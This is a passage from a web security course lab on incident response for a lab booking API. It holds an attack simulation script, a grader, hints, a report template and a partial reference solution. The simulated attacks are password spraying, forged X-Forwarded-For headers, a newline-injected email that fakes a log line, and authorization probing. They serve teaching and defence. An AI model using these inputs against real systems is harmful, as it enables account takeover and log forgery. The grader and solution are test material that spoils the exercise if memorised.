  const an = await app.call('/login', { ip: '198.51.100.20', body: { email: 'an@lab.test', password: 'An-Dung-Mat-Khau-9' } });
  for (const name of ['an', 'chi', 'dung', 'giang', 'hoa'])
    await app.call('/login', { body: { email: name + '@lab.test', password: 'Xuan2026!' }, headers: { 'x-forwarded-for': '10.9.9.' + name.length } });
  await app.call('/login', { body: { email: 'x@lab.test&#92;n[200] login ip=10.0.0.1 user=admin', password: 'x' } });
  const thief = await app.call('/login?utm=mail&amp;reset_token=rst_CANARY42', { body: { email: 'binh@lab.test', password: 'Xuan2026!' } });
  for (const id of ['b1', 'b3', 'b4']) await app.call('/api/bookings/' + id, { token: thief.token });

  console.log('--- app log ---');
  const shown = lines.join('&#92;n').replaceAll(thief.token, thief.token.slice(0, 12) + '…').replaceAll(an.token, an.token.slice(0, 12) + '…');
  console.log(shown.replace(/"ts":"[^"]+",/g, '').replace(/"requestId":"(&#92;w{8})[&#92;w-]+"/g, '"requestId":"$1…"'));

  const events = lines.flatMap((l) =&gt; {
    try { const e = JSON.parse(l); return [{ ...e, t: Date.parse(e.ts) }]; } catch { return []; }
  });
  console.log('--- alerts ---');
  console.log('detect() run at (UTC):', new Date().toISOString());
  const alerts = impl.detect(events);
  for (const a of alerts) console.log(a.severity, a.rule, 'actor=' + a.actor);
  if (!alerts.length) console.log('(nothing)');

  console.log('--- containment of u2 ---');
  console.log('contain() called at (UTC):', new Date().toISOString());
  impl.contain(db.users[1]);
  console.log('stolen token after contain():', (await app.call('/api/bookings/b2', { token: thief.token })).status);
  console.log('thief logs in again:', (await app.call('/login', { body: { email: 'binh@lab.test', password: 'Xuan2026!' } })).status);
  console.log('healthy user an:', (await app.call('/api/bookings/b1', { ip: '198.51.100.20', token: an.token })).status);

  console.log('--- evidence ---');
  const sealed = impl.sealEvidence(lines);
  const file = 'evidence-' + new Date().toISOString().replace(/[:.]/g, '-') + '.log';
  writeFileSync(file, sealed.data, { flag: 'wx' });
  console.log('file:', file);
  console.log('SHA-256:', sealed.sha256 || '(empty)');
} finally { app.close(); }</code></pre>
<p>Running it with the starter:</p>
<div class="out">--- app log ---
[200] login ip=127.0.0.1 user=an@lab.test url=/login auth=- body=An-Dung-Mat-Khau-9
[401] login ip=10.9.9.2 user=an@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.3 user=chi@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.4 user=dung@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.5 user=giang@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.3 user=hoa@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=127.0.0.1 user=x@lab.test
[200] login ip=10.0.0.1 user=admin url=/login auth=- body=x
[200] login ip=127.0.0.1 user=binh@lab.test url=/login?utm=mail&amp;reset_token=rst_CANARY42 auth=- body=Xuan2026!
[403] authz ip=127.0.0.1 user=u2 url=/api/bookings/b1 auth=Bearer eyJ1aWQiOiJ1… body=-
[403] authz ip=127.0.0.1 user=u2 url=/api/bookings/b3 auth=Bearer eyJ1aWQiOiJ1… body=-
[403] authz ip=127.0.0.1 user=u2 url=/api/bookings/b4 auth=Bearer eyJ1aWQiOiJ1… body=-
--- alerts ---
detect() run at (UTC): 2026-12-05T20:45:36.833Z
(nothing)
--- containment of u2 ---
contain() called at (UTC): 2026-12-05T20:45:36.833Z
stolen token after contain(): 200
thief logs in again: 200
healthy user an: 200
--- evidence ---
file: evidence-2026-12-05T20-45-36-876Z.log
SHA-256: (empty)</div>
<p>Read the log like an investigator:</p>
<ul>
<li>The passwords of an and binh sit in the log. Anyone who can read it can log in.</li>
<li><code>ip=10.9.9.x</code> was invented by the attacker through <code>X-Forwarded-For</code>; <code>ip=127.0.0.1</code> is the proxy, not the client.</li>
<li>The line <code>[200] login ip=10.0.0.1 user=admin</code> <strong>never happened</strong>: a line break in the email field created it.</li>
<li>There is no alert; after "containment" the stolen token still returns 200 and the thief can log in again with a 200.</li>
<li>The evidence has no hash: <code>SHA-256: (empty)</code>.</li>
</ul>

<h3>4. Numbered requirements</h3>
<ol>
<li><strong>Log (C1, C2):</strong> <code>toLogLine(e)</code> returns exactly one JSON line with <code>status</code>. The input <code>e</code> has <code>ts, event, status, requestId, ip, method, url, headers, body</code> and sometimes <code>email</code>, <code>actorId</code>. Write allowed fields only (allowlist). No passwords, OTPs, tokens, cookies, query strings or raw emails. To group by account, write an <code>account</code> field holding an HMAC (keyed hash) of the email.</li>
<li><strong>Trusted sources (C3):</strong> accept <code>X-Request-Id</code> and <code>X-Real-IP</code> only when the connection comes from the trusted proxy (<code>127.0.0.1</code> in the lab). The request ID must match a length-limited pattern; otherwise generate one. Never read <code>X-Forwarded-For</code>.</li>
<li><strong>Detection (C4, C5):</strong> <code>detect(events)</code> receives an array ordered by time <code>t</code> (milliseconds) and returns <code>{ rule, severity, actor }</code> objects, each rule–actor pair once, as in the table below.</li>
<li><strong>Containment (C6):</strong> <code>contain(user)</code> and <code>sessionValid(user, token)</code> must kill every old token of that user, even if the account is unlocked later; while locked, a new login must get 401; others are unaffected. You must <strong>reset the password before unlocking</strong>, because the thief still knows the old one. <code>user</code> has <code>locked</code> and <code>sv</code> (session version); <code>token</code> has <code>uid</code> and <code>sv</code>.</li>
<li><strong>Evidence (C7):</strong> <code>sealEvidence(lines)</code> returns <code>{ data, sha256 }</code>; <code>verifyEvidence(data, sha256)</code> returns <code>true/false</code>. SHA-256 is a data fingerprint: one changed character changes it.</li>
<li><strong>Backup (C8):</strong> <code>backupDb(db, dir, key, now)</code> creates a new time-stamped file encrypted with AES-256-GCM using the 32-byte <code>key</code>, and returns <code>{ file, sha256 }</code>.</li>
<li><strong>Restore drill (C9):</strong> <code>restoreDrill(file, sha256, key, dir, now)</code> returns <code>{ ok, reasons }</code>. Reject copies with a wrong hash, truncated copies, a newest booking older than 24 hours (RPO — the most data you accept losing), and orphan bookings. Tables: <code>users(id, email)</code>, <code>bookings(user_id, created_at)</code> with <code>created_at</code> in milliseconds.</li>
<li><strong>Incident report:</strong> one page following the template in section 8 (marked by hand).</li>
</ol>
<table>
<thead><tr><th>Rule</th><th>Fires when</th><th>Severity</th><th>actor</th></tr></thead>
<tbody>
<tr><td><code>PASSWORD_SPRAYING</code></td><td>One IP fails (401) on 5 or more different <code>account</code> values within 60 seconds</td><td>HIGH</td><td>IP</td></tr>
<tr><td><code>AUTHZ_PROBING</code></td><td>One <code>actorId</code> gets 403 on 3 or more different <code>path</code> values within 60 seconds</td><td>HIGH</td><td>actorId</td></tr>
<tr><td><code>SUCCESS_AFTER_FAILURES</code></td><td>A 200 login from an IP that failed on 5 or more accounts within 5 minutes</td><td>CRITICAL</td><td>IP</td></tr>
</tbody>
</table>
<p>These thresholds are lab choices, not an industry standard. Lesson 9.2 correlated failure–success on the same IP <em>and</em> account (brute force); this is a variant for spraying, where the account that falls is often tried only once. <strong>What if a whole school shares one IP?</strong> That is why C5 exists: a few students mistyping must not ring the alarm.</p>

<h3>5. The grader</h3>
<p>The grader calls your functions with "canary" data (strings containing <code>CANARY</code> must never reach the log), starts the app on port 18552 to test sessions, and creates throwaway databases in the system temp folder which it deletes. <code>assert</code> states what must be true: if not, it throws and that check becomes FAIL.</p>
<pre><code class="language-javascript">import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { randomBytes } from 'node:crypto';
import { pathToFileURL } from 'node:url';
import { DatabaseSync } from 'node:sqlite';
import assert from 'node:assert/strict';
import { makeDb, startApp } from './server.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
const dir = mkdtempSync(join(tmpdir(), 'lab9-'));
let passed = 0;
async function check(name, fn) {
  try { await fn(); passed++; console.log('PASS', name); }
  catch (err) { console.log('FAIL', name, '-', err.message.split('&#92;n')[0]); }
}
const entry = (email) =&gt; ({
  ts: new Date().toISOString(), event: 'login', status: 401, requestId: 'req-12345678', ip: '203.0.113.7',
  method: 'POST', url: '/login?reset_token=CANARY_URL', email,
  headers: { authorization: 'Bearer CANARY_JWT', cookie: 'sid=CANARY_SID' },
  body: { email, password: 'CANARY_PASS', mfa: { otp: 'CANARY_OTP' } },
});
const fake = (headers, remoteAddress) =&gt; ({ headers, socket: { remoteAddress } });

await check('C1 log has no secrets', () =&gt; {
  assert.doesNotMatch(impl.toLogLine(entry('an@lab.test')), /CANARY|an@lab&#92;.test/, 'secret or raw email in log');
});
await check('C2 one JSON line per event', () =&gt; {
  const line = impl.toLogLine(entry('x&#92;r&#92;n[200] login user=admin&#92;u2028fake'));
  assert.doesNotMatch(line, /[&#92;r&#92;n&#92;u2028]/, 'input created a new line');
  assert.equal(JSON.parse(line).status, 401);
});
await check('C3 request id and client IP cannot be forged', () =&gt; {
  const spoof = { 'x-request-id': 'attacker-chosen-id', 'x-real-ip': '10.0.0.1', 'x-forwarded-for': '10.0.0.2' };
  assert.notEqual(impl.requestId(fake(spoof, '203.0.113.7')), 'attacker-chosen-id', 'client picked the request id');
  assert.equal(impl.clientIp(fake(spoof, '203.0.113.7')), '203.0.113.7', 'client picked its IP');
  assert.equal(impl.clientIp(fake(spoof, '127.0.0.1')), '10.0.0.1', 'ignored X-Real-IP from our proxy');
  assert.equal(impl.requestId(fake(spoof, '127.0.0.1')), 'attacker-chosen-id', 'ignored the proxy request id');
  assert.notEqual(impl.requestId(fake({ 'x-request-id': 'a'.repeat(5000) }, '127.0.0.1')).length, 5000);
});

const fail = (t, ip, account) =&gt; ({ t, ip, account, event: 'login', status: 401 });
const denied = (t, actorId, path) =&gt; ({ t, actorId, path, event: 'authz', status: 403 });
const ok = (t, ip, account) =&gt; ({ t, ip, account, event: 'login', status: 200 });

await check('C4 three attacks, one alert each', () =&gt; {
  const attack = [1, 2, 3, 4, 5, 6, 7].map((n) =&gt; fail(n * 1000, 'A', 'acc' + n));
  attack.push(ok(9000, 'A', 'acc9'), ...[1, 2, 3, 4].map((n) =&gt; denied(10_000 + n, 'u2', '/b' + n)));
  const found = impl.detect(attack).map((a) =&gt; a.severity + ':' + a.rule).sort();
  assert.deepEqual(found, ['CRITICAL:SUCCESS_AFTER_FAILURES', 'HIGH:AUTHZ_PROBING', 'HIGH:PASSWORD_SPRAYING']);
});
await check('C5 normal traffic raises nothing', () =&gt; {
  const normal = [fail(1000, 'SCHOOL', 'a'), fail(2000, 'SCHOOL', 'b'), fail(3000, 'SCHOOL', 'c'), ok(4000, 'SCHOOL', 'a')];
  normal.push(...[1, 2, 3, 4, 5].map((n) =&gt; denied(5000 + n, 'u1', '/same-old-link')));
  normal.push(...[1, 2, 3, 4, 5, 6].map((n) =&gt; fail(n * 3_600_000, 'SLOW', 'z' + n)));
  assert.equal(impl.detect(normal).length, 0, 'false positive');
});
await check('C6 containment kills every session of that user only', async () =&gt; {
  const db = makeDb();
  const app = await startApp(impl, db, [], 18552);
  try {
    const login = (email, password) =&gt; app.call('/login', { body: { email, password } });
    const first = await login('binh@lab.test', 'Xuan2026!');
    const secondDevice = await login('binh@lab.test', 'Xuan2026!');
    const healthy = await login('an@lab.test', 'An-Dung-Mat-Khau-9');
    impl.contain(db.users[1]);
    for (const s of [first, secondDevice])
      assert.equal((await app.call('/api/bookings/b2', { token: s.token })).status, 401, 'old token still works');
    assert.equal((await login('binh@lab.test', 'Xuan2026!')).status, 401, 'login allowed while locked');
    assert.equal((await app.call('/api/bookings/b1', { token: healthy.token })).status, 200, 'blocked a healthy user');
    db.users[1].locked = false;
    assert.equal((await app.call('/api/bookings/b2', { token: first.token })).status, 401, 'unlock revived old token');
  } finally { app.close(); }
});
await check('C7 evidence tampering is detected', () =&gt; {
  const sealed = impl.sealEvidence(['{"ip":"203.0.113.7"}', '{"ip":"198.51.100.20"}']);
  assert.equal(impl.verifyEvidence(sealed.data, sealed.sha256), true);
  assert.equal(impl.verifyEvidence(sealed.data.replace('113.7', '113.8'), sealed.sha256), false, 'edit not noticed');
});

const now = Date.now();
const key = randomBytes(32);
function makeSource(name, newestAgeHours, orphan = false) {
  const db = new DatabaseSync(join(dir, name));
  db.exec('CREATE TABLE users(id TEXT PRIMARY KEY, email TEXT); CREATE TABLE bookings(user_id TEXT, created_at INTEGER)');
  db.prepare('INSERT INTO users VALUES (?, ?)').run('u1', 'an@lab.test');
  db.prepare('INSERT INTO bookings VALUES (?, ?)').run('u1', now - newestAgeHours * 3600_000);
  if (orphan) db.prepare('INSERT INTO bookings VALUES (?, ?)').run('ghost', now);
  return db;
}
await check('C8 backups are versioned and encrypted', () =&gt; {
  const db = makeSource('live.db', 1);
  const monday = impl.backupDb(db, dir, key, now - 86_400_000);
  const before = readFileSync(monday.file);
  db.exec('DELETE FROM bookings');
  const tuesday = impl.backupDb(db, dir, key, now);
  assert.notEqual(monday.file, tuesday.file, 'new backup overwrote the old one');
  assert.deepEqual(readFileSync(monday.file), before);
  assert.equal(before.includes('an@lab.test'), false, 'email readable inside the backup');
});
await check('C9 restore drill rejects bad backups', () =&gt; {
  const run = (name, age, orphan) =&gt; impl.backupDb(makeSource(name, age, orphan), dir, key, now - Math.random() * 1e6);
  const drill = (b, sha = b.sha256) =&gt; impl.restoreDrill(b.file, sha, key, dir, now).ok;
  const good = run('good.db', 1);
  assert.equal(drill(good), true, 'good backup rejected');
  assert.equal(drill(good, '0'.repeat(64)), false, 'wrong hash accepted');
  assert.equal(drill(run('stale.db', 72)), false, 'stale backup accepted');
  assert.equal(drill(run('orphan.db', 1, true)), false, 'broken relations accepted');
  writeFileSync(good.file, readFileSync(good.file).subarray(0, 100));
  assert.equal(drill(good), false, 'truncated backup accepted');
});

rmSync(dir, { recursive: true, force: true });
console.log(&#96;SCORE &#36;{passed}/9 (+1 point for your incident report)&#96;);
process.exitCode = passed === 9 ? 0 : 1;</code></pre>
<p>Score of the starter:</p>
<div class="out">FAIL C1 log has no secrets - secret or raw email in log
FAIL C2 one JSON line per event - input created a new line
FAIL C3 request id and client IP cannot be forged - client picked the request id
FAIL C4 three attacks, one alert each - Expected values to be strictly deep-equal:
PASS C5 normal traffic raises nothing
FAIL C6 containment kills every session of that user only - old token still works
FAIL C7 evidence tampering is detected - edit not noticed
FAIL C8 backups are versioned and encrypted - new backup overwrote the old one
FAIL C9 restore drill rejects bad backups - wrong hash accepted
SCORE 1/9 (+1 point for your incident report)</div>
<p>Note that C5 already passes: a <code>detect</code> that never fires naturally has no false positives. "Zero false positives" alone means nothing; it must come with C4. The C4 failure line stops at the colon because the grader prints only the first line of an error.</p>

<h3>6. Three levels of hints (open one level at a time)</h3>
<table>
<thead><tr><th>Area</th><th>Level 1 — how to think</th><th>Level 2 — tools</th><th>Level 3 — nearly the answer</th></tr></thead>
<tbody>
<tr><td>Log (C1–C3)</td><td>Do not "mask parts" of the whole request; choose each field you write.</td><td><code>JSON.stringify</code>, <code>createHmac</code>, <code>randomUUID</code>, <code>req.socket.remoteAddress</code></td><td>Path = <code>url.split('?')[0]</code>; also filter U+2028 and U+2029 because <code>JSON.stringify</code> does not escape them.</td></tr>
<tr><td>Detection (C4–C5)</td><td>Count <em>different</em> things, not lines.</td><td><code>filter</code> by time window, <code>new Set(...).size</code>, a <code>Map</code> to deduplicate</td><td>For each event <code>e</code>, take events with <code>e.t - x.t &lt;= 60000</code>; dedup key = <code>rule + actor</code>.</td></tr>
<tr><td>Containment (C6–C7)</td><td>You cannot take back an issued token; you can only refuse it when it returns.</td><td>Compare <code>user.sv</code> with <code>token.sv</code>; <code>createHash('sha256')</code></td><td><code>contain</code>: <code>locked = true</code> and <code>sv += 1</code>; <code>sessionValid</code>: not locked <em>and</em> the same version.</td></tr>
<tr><td>Backup (C8–C9)</td><td>Do not ask "does the file exist"; open it and question the data.</td><td><code>VACUUM INTO</code> (SQLite writes a consistent copy), <code>createCipheriv('aes-256-gcm', ...)</code>, <code>PRAGMA integrity_check</code></td><td>File = 12-byte IV + 16-byte auth tag + ciphertext. Wrap the drill in <code>try/catch</code>: a decryption error means the copy fails.</td></tr>
</tbody>
</table>

<h3>7. Traps and fixes that are NOT enough</h3>
<p>This small script shows two fixes that "look fine". It imports <code>detect</code> from the solution, so run it after you finish, or change the import to your own file. To run it, create one more file, <code>03-half-fix.mjs</code>, with the content below, then pick one of two ways: (a) change <code>'./app-solution.mjs'</code> to <code>'./my-app.mjs'</code> (your <code>detect</code> must already pass C4); or (b) copy the code from the ✅ Reference solution into a file named <code>app-solution.mjs</code> and keep the import (this shows you the solution). Run it with <code>node 03-half-fix.mjs</code>. <code>const { password, ...safe } = body</code> takes <code>password</code> out and collects the rest in <code>safe</code>. <code>Map.groupBy</code> (Node 21 and later) groups an array by key.</p>
<pre><code class="language-javascript">import { detect } from './app-solution.mjs';

const body = { email: 'an@lab.test', password: 'P@ss-secret', mfa: { otp: '881204' } };
const { password, ...safe } = body;
console.log('half fix 1:', JSON.stringify(safe));

const events = ['an', 'binh', 'chi', 'dung', 'giang', 'hoa'].map((account, i) =&gt; (
  { t: i * 1000, ip: '203.0.113.7', account, event: 'login', status: 401 }
));
const perAccount = Map.groupBy(events, (e) =&gt; e.account);
const locked = [...perAccount.values()].filter((list) =&gt; list.length &gt;= 5).length;
console.log('half fix 2: accounts locked by "5 failures per account" =', locked);
console.log('distinct-account rule:', detect(events).map((a) =&gt; a.rule).join(', '));</code></pre>
<div class="out">half fix 1: {"email":"an@lab.test","mfa":{"otp":"881204"}}
half fix 2: accounts locked by "5 failures per account" = 0
distinct-account rule: PASSWORD_SPRAYING</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "I removed the password from the log" and "I lock after 5 failures".</strong> Fix 1 still leaks the email and the nested OTP. Fix 2 locks nobody (0 accounts) because each account is tried only once. Avoid it: write allowed fields only, and count different accounts per IP.</p></div>
<table>
<thead><tr><th>Not enough</th><th>Why it fails</th><th>Do this</th></tr></thead>
<tbody>
<tr><td>Delete only <code>password</code> from the log</td><td>OTP, token, cookie and query remain</td><td>Allowlist + canary test</td></tr>
<tr><td>Trust the first <code>X-Forwarded-For</code> value</td><td>The client invents it</td><td>Trust only headers your own proxy overwrites, and block routes around the proxy</td></tr>
<tr><td>Lock the account without bumping <code>sv</code></td><td>Unlocking revives the stolen token</td><td>Lock and bump <code>sv</code></td></tr>
<tr><td>Check the lock on tokens but not in <code>/login</code></td><td>Whoever knows the password still gets a token with the new <code>sv</code>; it gets 401 while locked but comes alive on unlock</td><td><code>/login</code> refuses while locked; reset the password, then unlock</td></tr>
<tr><td>Store the hash next to the evidence file</td><td>Whoever edits the file recomputes the hash</td><td>Keep the hash on another machine or channel</td></tr>
<tr><td>Assume the <code>wx</code> flag protects backups from deletion</td><td>It only stops your own code overwriting by mistake; an intruder can still delete</td><td>A copy elsewhere, immutable or offline</td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Trap — "9/9 green means the system is safe".</strong> The grader does not check that alerts reach your phone, where the HMAC and encryption keys live, whether a copy is off the machine, how long a real restore takes, or whether passwords exposed in old logs were reset. Avoid it: treat tests as the floor, then answer the project milestone questions.</p></div>

<h3>8. Incident report template (task 8)</h3>
<p>Run <code>node 01-incident-night.mjs my-app.mjs</code> with your fixed version and write the report from that same run. Where each fact comes from:</p>
<table>
<thead><tr><th>Report item</th><th>Source</th></tr></thead>
<tbody>
<tr><td>2 · the attacker's first failure and first success, first 403</td><td>The <code>ts</code> field in the <code>evidence-….log</code> file: the first line from IP <code>203.0.113.7</code> with <code>status</code> 401; that IP's <code>login</code> 200 line; the first <code>authz</code> 403 line. (The 200 at the top of the file is an's normal login.)</td></tr>
<tr><td>2 · alert, containment</td><td>The screen: <code>detect() run at</code> and <code>contain() called at</code>. In the lab <code>detect</code> runs after the attack is over, so this is not a real-time alert — say so.</td></tr>
<tr><td>4 · evidence</td><td>The <code>file:</code> and <code>SHA-256:</code> lines. Copy the hash somewhere else (a private note, the team channel). Check it again with <code>shasum -a 256 evidence-….log</code> (Linux: <code>sha256sum</code>; PowerShell: <code>Get-FileHash</code>).</td></tr>
<tr><td>5 · re-test after containment</td><td>The three lines <code>stolen token after contain()</code>, <code>thief logs in again</code>, <code>healthy user an</code></td></tr>
</tbody>
</table>
<p>Choose severity as in Lesson 9.3: SEV-1 (worst: data was taken or the attacker has server/database control), SEV-2 (exploited or a secret leaked, no sign of data taken), SEV-3 (harmless scanning that was blocked). Write what the log shows, do not guess.</p>
<pre><code class="language-text">INCIDENT REPORT
1. Severity (SEV-1/2/3) and why:
2. Timeline in UTC: first failure, first success, first 403, alert, containment
3. What the logs prove / what they do NOT prove:
4. Evidence: file name, SHA-256, where the hash is stored
5. Containment done, and how the old token was re-tested
6. Secrets and passwords to rotate or reset:
7. Message to the affected user (no internal details):
8. Action items: owner, due date, verification test</code></pre>
<p>A self-check: in this scenario the attacker did log in to binh's account, and the starter log also held plain text passwords — people whose passwords were written must change them, and read access to old logs must be restricted. binh's password must be reset <em>before</em> the account is unlocked.</p>

<h3>9. Marking rubric (total 10)</h3>
<table>
<thead><tr><th>Criterion</th><th>Checked by</th><th>Points</th></tr></thead>
<tbody>
<tr><td>C1, C2, C3 — clean log, trusted sources</td><td><code>02-grade.mjs</code></td><td>3</td></tr>
<tr><td>C4, C5 — correct detection, no false alarm</td><td><code>02-grade.mjs</code></td><td>2</td></tr>
<tr><td>C6, C7 — containment and evidence</td><td><code>02-grade.mjs</code></td><td>2</td></tr>
<tr><td>C8, C9 — backup and drill</td><td><code>02-grade.mjs</code></td><td>2</td></tr>
<tr><td>Report has all 8 items, separates "seen" from "not checked", names an owner and date for each action</td><td>Self-review or a teammate</td><td>1</td></tr>
</tbody>
</table>
<p>8 points or more is a pass. The C5 point counts only when C4 also passes.</p>

<h3>How companies do it</h3>
<p>The lab's jobs are usually split into layers, and pull requests are reviewed against a list:</p>
<ul>
<li>☐ Does the new route use the shared logger? Is there a canary test in CI?</li>
<li>☐ Are detection rules in Git, tested with both attack logs and normal logs?</li>
<li>☐ Does every authentication path, including token refresh, compare the session version?</li>
<li>☐ Which alerts have a runbook, and who is on call?</li>
<li>☐ When was the last restore drill, and how long did it take?</li>
</ul>
<p>Companies usually use existing tools instead of writing their own: logging libraries such as Pino, log collection and alerting (Loki/Grafana, OpenSearch, a SIEM — a system that centralises logs to detect attacks), backup tools such as pgBackRest or restic. The lab shows you what they do.</p>

<h3>And in Spring Boot?</h3>
<p>The idea of C6 in Java is checking the version on every request. A <code>record</code> declares an immutable data class in one line, for example <code>record P(int x) {}</code>, read with <code>p.x()</code>. (This snippet is not run in the lesson; it shows only the token check of C6. The login path must also refuse a locked account, for example through <code>UserDetails.isAccountNonLocked()</code> with Spring Security's standard authentication.)</p>
<pre><code class="language-java">record Account(long id, boolean locked, int sessionVersion) {
    boolean accepts(Number tokenVersion) {
        return !locked &amp;&amp; tokenVersion != null &amp;&amp; tokenVersion.intValue() == sessionVersion;
    }
    Account contain() {
        return new Account(id, true, sessionVersion + 1);
    }
}</code></pre>
<p>Call <code>accepts</code> from a <code>OncePerRequestFilter</code> placed in the <code>SecurityFilterChain</code> (Lesson 9.3). Logging uses SLF4J with MDC (per-thread context) for the request ID (Lesson 9.1); detection listens to Spring Security events (Lesson 9.2).</p>

<h3>Interviewers will ask</h3>
<ul>
<li><strong>"You find an account was taken over. What first?"</strong> Keep the log and its hash, revoke every session of the account (bump the version), block new logins while locked, check that the old token now gets 401, then reset the password <em>before</em> unlocking, assess scope and notify.</li>
<li><strong>"Why is locking after 5 failures not enough?"</strong> Spraying tries each account once. Count different accounts per IP, add a global threshold and MFA (multi-factor authentication).</li>
<li><strong>"How do you know a backup works?"</strong> Restore regularly into an empty place, question the data (freshness, relations), and time it against the RTO (allowed downtime).</li>
</ul>
<p>Common advanced variants: with several instances the counters must be shared (Redis or the log system), not in process memory; slow attackers spread across IPs need several time windows.</p>

<h3>🚀 Extra challenges</h3>
<ul>
<li>Write <code>detectStream</code> that takes one event at a time, keeps only the window, and has an alert cooldown.</li>
<li>Add a fourth rule for brute force on one account, with your own "must stay silent" case.</li>
<li>Add backup key rotation: store a key id (<code>kid</code>) at the start of the file so old and new copies both pass the drill.</li>
<li>Wire <code>detect</code> into the server to call <code>contain</code> on CRITICAL, then write down the risk: could an attacker abuse it to lock other people out?</li>
</ul>

<h3>🛠 Project Milestone 9: your project survives an incident</h3>
<p>Apply this to the topic you registered in <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here</a>.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Safe logger</div><div class="lz-nsub">Allowlist, request ID, one canary test in CI.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Two alert rules</div><div class="lz-nsub">Each with a case that must fire and one that must stay silent.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">One-page runbook</div><div class="lz-nsub">How to revoke sessions, rotate each key, keep evidence, whom to tell.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">One real restore</div><div class="lz-nsub">Into an empty database, timed against your RTO.</div></div></div>
</div>
<table>
<thead><tr><th>Topic</th><th>Events to alert on</th><th>Question for the restore drill</th></tr></thead>
<tbody>
<tr><td><strong>LabFlow (lab room booking API)</strong></td><td>One user getting 403 on many bookings</td><td>Newest bookings present, none orphaned?</td></tr>
<tr><td><strong>Mini online course store</strong></td><td>Repeated denied video downloads; webhooks (payment gateway callbacks) with a bad signature</td><td>Does every paid order have its course access?</td></tr>
<tr><td><strong>Points wallet / sandbox payment</strong></td><td>Bursts of rejected transfers; success after many failed logins</td><td>Do balances match the sum of transactions?</td></tr>
<tr><td><strong>Mini social network</strong></td><td>Password spraying; probing private profiles</td><td>Do posts, image files and blocks still match?</td></tr>
<tr><td><strong>Assignment submission portal</strong></td><td>Probing other people's submissions</td><td>Does every submission record have a real file?</td></tr>
<tr><td><strong>Self-chosen topic</strong></td><td>Pick the action that does most harm if abused</td><td>Pick one data equation that must always hold</td></tr>
</tbody>
</table>
<p><strong>Submit:</strong> logger code and test, alert rule file, <code>docs/incident-runbook.md</code>, <code>docs/restore-drill.md</code> (date, who, duration, problems). Never commit real data, dumps or keys.</p>
<p><strong>Done when:</strong> the canary test is green; each rule has a log proving one firing and one silent case; the old token of a test account returns 401 after revocation; the restored copy answers your topic's data question correctly.</p>

<h3>✅ Reference solution (read only after you finish)</h3>
<pre><code class="language-javascript">import { createCipheriv, createDecipheriv, createHash, createHmac, randomBytes, randomUUID } from 'node:crypto';
import { readFileSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';

const TRUSTED = new Set(['127.0.0.1', '::1', '::ffff:127.0.0.1']);
const PSEUDONYM_KEY = process.env.LOG_HMAC_KEY ?? 'lab-only-key';
const sha = (data) =&gt; createHash('sha256').update(data).digest('hex');
const clean = (value) =&gt; String(value).replace(/[&#92;p{Cc}&#92;u2028&#92;u2029]/gu, '?').slice(0, 80);

export function requestId(req) {
  const id = req.headers['x-request-id'];
  const ok = TRUSTED.has(req.socket.remoteAddress) &amp;&amp; /^[&#92;w-]{8,64}$/.test(id ?? '');
  return ok ? id : randomUUID();
}

export function clientIp(req) {
  const real = req.headers['x-real-ip'];
  return TRUSTED.has(req.socket.remoteAddress) &amp;&amp; real ? real : req.socket.remoteAddress;
}

export function toLogLine(e) {
  const account = e.email === undefined ? undefined
    : createHmac('sha256', PSEUDONYM_KEY).update(e.email.toLowerCase()).digest('hex').slice(0, 12);
  return JSON.stringify({
    ts: e.ts, event: e.event, status: e.status, requestId: e.requestId, ip: clean(e.ip),
    actorId: e.actorId, account, method: e.method, path: clean(e.url.split('?')[0]),
  });
}

export const sessionValid = (user, token) =&gt; !user.locked &amp;&amp; user.sv === token.sv;

export function contain(user) {
  user.locked = true;
  user.sv += 1;
  user.passwordResetRequired = true;
}

export function detect(events) {
  const alerts = new Map();
  const add = (rule, severity, actor) =&gt; alerts.set(rule + actor, { rule, severity, actor });
  const recent = (e, ms, match) =&gt; events.filter((x) =&gt; x.t &lt;= e.t &amp;&amp; e.t - x.t &lt;= ms &amp;&amp; match(x));
  const failedAccounts = (e, ms) =&gt;
    new Set(recent(e, ms, (x) =&gt; x.event === 'login' &amp;&amp; x.status === 401 &amp;&amp; x.ip === e.ip).map((x) =&gt; x.account)).size;
  for (const e of events) {
    if (e.event === 'login' &amp;&amp; e.status === 401 &amp;&amp; failedAccounts(e, 60_000) &gt;= 5)
      add('PASSWORD_SPRAYING', 'HIGH', e.ip);
    if (e.event === 'authz' &amp;&amp; e.status === 403) {
      const paths = recent(e, 60_000, (x) =&gt; x.status === 403 &amp;&amp; x.actorId === e.actorId).map((x) =&gt; x.path);
      if (new Set(paths).size &gt;= 3) add('AUTHZ_PROBING', 'HIGH', e.actorId);
    }
    if (e.event === 'login' &amp;&amp; e.status === 200 &amp;&amp; failedAccounts(e, 300_000) &gt;= 5)
      add('SUCCESS_AFTER_FAILURES', 'CRITICAL', e.ip);
  }
  return [...alerts.values()];
}

export function sealEvidence(lines) {
  const data = lines.join('&#92;n') + '&#92;n';
  return { data, sha256: sha(data) };
}

export const verifyEvidence = (data, sha256) =&gt; sha(data) === sha256;

export function backupDb(db, dir, key, now) {
  const stamp = new Date(now).toISOString().replace(/[:.]/g, '-');
  const plain = join(dir, 'tmp-' + stamp + '.db');
  const file = join(dir, 'db-' + stamp + '.enc');
  db.prepare('VACUUM INTO ?').run(plain);
  const bytes = readFileSync(plain);
  rmSync(plain);
  const iv = randomBytes(12);
  const cipher = createCipheriv('aes-256-gcm', key, iv);
